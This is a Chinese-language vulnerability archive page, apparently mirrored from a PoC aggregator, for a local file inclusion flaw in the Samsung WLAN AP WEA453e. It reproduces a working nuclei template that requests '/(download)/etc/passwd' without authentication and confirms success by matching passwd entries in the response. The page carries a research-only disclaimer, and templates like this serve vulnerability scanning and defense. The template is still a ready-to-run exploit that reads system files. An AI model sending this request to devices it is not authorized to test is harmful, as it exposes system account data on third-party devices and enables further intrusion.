---
title: 'samsung-wlan-ap-lfi: Samsung WLAN AP WEA453e - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Samsung WLAN AP WEA453e
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/samsung/samsung-wlan-ap-lfi.yaml
biupoc_url: https://poc.biu.life/ti/FN9wE4r5Q-MOJ44JbTtkgBtDm8FP89HUGBw0DQ1zsHRplhvdnhQoGlOEb5IEJs9E8eRQCYDBUvSNgoURwkXYKK2HL-_nIcEtprvFzP1iP4oTnH180PUH
references:
- https://omriinbar.medium.com/samsung-wlan-ap-wea453e-vulnerabilities-7aa4a57d4dba
- https://www.vulncheck.com/advisories/samsung-wlan-ap-wea453e-unauthenticated-rce
- https://gbhackers.com/samsung-wlan-ap-flaws/
- https://beaglesecurity.com/blog/vulnerability/samsung-wlan-ap-wea453e-rce.html
- https://s4e.io/tools/samsung-wlan-ap-remote-code-execution
- https://github.com/advisories/GHSA-93wv-9xc2-q2rq
- https://www.linkedin.com/posts/lewiscombs_samsung-wlan-ap-flaws-let-remote-attackers-activity-7351333293478326273-mAqw
---

# samsung-wlan-ap-lfi: Samsung WLAN AP WEA453e - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/FN9wE4r5Q-MOJ44JbTtkgBtDm8FP89HUGBw0DQ1zsHRplhvdnhQoGlOEb5IEJs9E8eRQCYDBUvSNgoURwkXYKK2HL-_nIcEtprvFzP1iP4oTnH180PUH) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Samsung WLAN AP WEA453e
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Samsung WLAN AP WEA453e is susceptible to local file inclusion vulnerabilities.

## PoC

```yaml
id: samsung-wlan-ap-lfi

info:
  name: Samsung WLAN AP WEA453e - Local File Inclusion
  author: pikpikcu
  severity: high
  description: Samsung WLAN AP WEA453e is susceptible to local file inclusion vulnerabilities.
  reference:
    - https://omriinbar.medium.com/samsung-wlan-ap-wea453e-vulnerabilities-7aa4a57d4dba
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N
    cvss-score: 8.6
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: xss,samsung,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/(download)/etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"
          - "bin:.*:1:1"
        part: body

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100e4c24c2dc9e1ad60087ef9f84efb46302f58b10ca63d764c33708c7201f1d392022100cd33262db3c63f8531f5ecf557cfd79141ee1629fcde642d46bcfdd09ab5b949:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_samsung-wlan-ap-lfi-samsung-wlan-ap-wea453e-local-file-inclusion.yaml`](../../pocs/2025/2025_samsung-wlan-ap-lfi-samsung-wlan-ap-wea453e-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/samsung/samsung-wlan-ap-lfi.yaml
- https://omriinbar.medium.com/samsung-wlan-ap-wea453e-vulnerabilities-7aa4a57d4dba
- https://www.vulncheck.com/advisories/samsung-wlan-ap-wea453e-unauthenticated-rce
- https://gbhackers.com/samsung-wlan-ap-flaws/
- https://beaglesecurity.com/blog/vulnerability/samsung-wlan-ap-wea453e-rce.html
- https://s4e.io/tools/samsung-wlan-ap-remote-code-execution
- https://github.com/advisories/GHSA-93wv-9xc2-q2rq
- https://www.linkedin.com/posts/lewiscombs_samsung-wlan-ap-flaws-let-remote-attackers-activity-7351333293478326273-mAqw
